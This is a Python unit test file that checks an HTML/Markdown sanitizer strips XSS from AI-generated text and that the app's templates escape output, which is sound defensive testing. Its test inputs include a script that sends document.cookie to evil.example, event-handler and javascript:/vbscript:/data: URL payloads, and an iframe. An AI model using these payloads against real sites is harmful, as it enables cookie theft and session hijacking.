"""Tests for XSS-safe rendering of AI text, Markdown output, and links (#2077)."""

import re
import sys
import types
import unittest
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

# Minimal stubs only when running under stripped system Python without Flask/dotenv/markupsafe
try:
    import dotenv as _dotenv  # noqa: F401
except ImportError:
    dotenv_stub = types.ModuleType("dotenv")
    dotenv_stub.load_dotenv = lambda *args, **kwargs: False
    sys.modules["dotenv"] = dotenv_stub

try:
    import markupsafe as _ms  # noqa: F401
except ImportError:
    import html as _html

    ms_stub = types.ModuleType("markupsafe")

    class _Markup(str):
        def __html__(self):
            return self

    ms_stub.Markup = _Markup
    ms_stub.escape = lambda s: _Markup(_html.escape(str(s), quote=True))
    sys.modules["markupsafe"] = ms_stub

from utils.text_sanitizer import (  # noqa: E402
    ALLOWED_HTML_TAGS,
    render_safe_markdown,
    render_safe_notes,
    sanitize_html,
)


class TestXSSSafeRendering2077(unittest.TestCase):
    def test_sanitize_html_strips_scripts_event_handlers_and_javascript_links(self):
        payload = (
            '<p class="lead" onclick="alert(1)" style="color:red">Hello '
            '<strong onmouseover="steal()">Candidate</strong></p>'
            '<script>fetch("https://evil.example/?c=" + document.cookie)</script>'
            '<img src="x" onerror="alert(2)">'
            '<svg onload="alert(3)"><circle/></svg>'
            '<iframe src="https://evil.example"></iframe>'
            '<a href="javascript:alert(4)" onclick="alert(5)">Bad JS Link</a> '
            '<a href="vbscript:msgbox(1)">Bad VB Link</a> '
            '<a href="data:text/html,<script>alert(6)</script>">Bad Data Link</a> '
            '<a href="https://careers.example.com/jobs" title="Jobs">Safe HTTPS</a> '
            '<a href="mailto:careers@example.com">Email Us</a>'
        )
        cleaned = str(sanitize_html(payload))

        self.assertNotIn("<script", cleaned.lower())
        self.assertNotIn("document.cookie", cleaned)
        self.assertNotIn("<img", cleaned.lower())
        self.assertNotIn("<svg", cleaned.lower())
        self.assertNotIn("<iframe", cleaned.lower())
        self.assertNotIn("onclick", cleaned.lower())
        self.assertNotIn("onmouseover", cleaned.lower())
        self.assertNotIn("onerror", cleaned.lower())
        self.assertNotIn("onload", cleaned.lower())
        self.assertNotIn("style=", cleaned.lower())
        self.assertNotIn("javascript:", cleaned.lower())
        self.assertNotIn("vbscript:", cleaned.lower())
        self.assertNotIn("data:text/html", cleaned.lower())

        # Benign text inside stripped unsafe links stays readable, without href
        self.assertIn("Bad JS Link", cleaned)
        self.assertIn("<strong>Candidate</strong>", cleaned)
        self.assertIn('<p class="lead">', cleaned)

        # Allowed http/https/mailto links keep safe href and gain rel="noopener..."
        self.assertIn('href="https://careers.example.com/jobs"', cleaned)
        self.assertIn('href="mailto:careers@example.com"', cleaned)
        self.assertIn("rel=\"noopener", cleaned)

    def test_markdown_conversion_uses_allowlist_and_restricts_links(self):
        ai_markdown = (
            "## Study Plan\n\n"
            "- Practice **SQL Joins** and *Graph Traversal*\n"
            "- Code sample: `SELECT * FROM jobs WHERE id = 1;`\n"
            "- Safe Docs: [Python Docs](https://docs.python.org/3/)\n"
            "- Safe HTTP: [Portal](http://campus.example.edu/portal)\n"
            "- Safe Mail: [Placement Cell](mailto:placement@example.edu)\n"
            "- Evil Link: [Claim Prize](javascript:alert('xss'))\n"
            "- Inline Attack: <script>alert(9)</script><b onclick=\"alert(10)\">Bold</b>"
            '<a href="javascript:evil()">Click</a><img src=x onerror=alert(11)>'
        )
        rendered = str(render_safe_markdown(ai_markdown))

        self.assertIn("<h2>Study Plan</h2>", rendered)
        self.assertIn("<ul>", rendered)
        self.assertIn("<strong>SQL Joins</strong>", rendered)
        self.assertIn("<em>Graph Traversal</em>", rendered)
        self.assertIn("<code>SELECT * FROM jobs WHERE id = 1;</code>", rendered)

        # Allowed schemes preserved with rel="noopener noreferrer"
        self.assertIn('href="https://docs.python.org/3/"', rendered)
        self.assertIn('href="http://campus.example.edu/portal"', rendered)
        self.assertIn('href="mailto:placement@example.edu"', rendered)
        self.assertIn('rel="noopener noreferrer"', rendered)

        # Disallowed tags, event handlers, and javascript URLs removed
        self.assertNotIn("<script", rendered.lower())
        self.assertNotIn("alert(9)", rendered)
        self.assertNotIn("onclick", rendered.lower())
        self.assertNotIn("onerror", rendered.lower())
        self.assertNotIn("<img", rendered.lower())
        self.assertNotIn("javascript:", rendered.lower())
        self.assertIn("Claim Prize", rendered)
        self.assertIn("<b>Bold</b>", rendered)

    def test_no_raw_unsafe_ai_text_or_unsanitized_js_interpolation(self):
        dashboard_html = (PROJECT_ROOT / "templates" / "dashboard.html").read_text(encoding="utf-8")
        self.assertNotIn("b.suggested_rewrite_formatted|safe", dashboard_html)
        self.assertNotIn("kh.highlighted_resume_html|safe", dashboard_html)
        self.assertIn("b.suggested_rewrite_formatted|sanitize_html", dashboard_html)
        self.assertIn("kh.highlighted_resume_html|sanitize_html", dashboard_html)

        formula_html = (PROJECT_ROOT / "templates" / "aptitude_formula_sheet.html").read_text(encoding="utf-8")
        self.assertNotIn("sheet.html_content|safe", formula_html)
        self.assertIn("sheet.html_content|sanitize_html", formula_html)

        analysis_js = (PROJECT_ROOT / "static" / "js" / "modules" / "analysis.js").read_text(encoding="utf-8")
        self.assertIn("escapeHtml(secData.summary", analysis_js)
        self.assertNotIn('title="${summary}">${summary}', analysis_js)

        legacy_js = (PROJECT_ROOT / "static" / "js" / "script.js").read_text(encoding="utf-8")
        self.assertIn("escapeHtml(secData.summary", legacy_js)
        self.assertIn("escapeHtml(fileName)", legacy_js)
        self.assertNotIn('title="${summary}">${summary}', legacy_js)

    def test_allowlist_contains_no_executable_tags_and_render_safe_notes_escapes(self):
        for dangerous_tag in ("script", "iframe", "object", "embed", "svg", "style"):
            self.assertNotIn(dangerous_tag, ALLOWED_HTML_TAGS)

        notes_out = str(
            render_safe_notes(
                '<script>alert(1)</script> Check https://example.com and javascript:alert(2)'
            )
        )
        self.assertNotIn("<script>", notes_out.lower())
        self.assertIn("&lt;script&gt;", notes_out)
        self.assertIn('href="https://example.com"', notes_out)
        self.assertIn("rel=\"noopener", notes_out)
        self.assertNotIn('href="javascript:', notes_out.lower())
        self.assertEqual(re.findall(r"<a\b(?![^>]*rel=\"noopener)[^>]*>", notes_out), [])


if __name__ == "__main__":
    unittest.main()
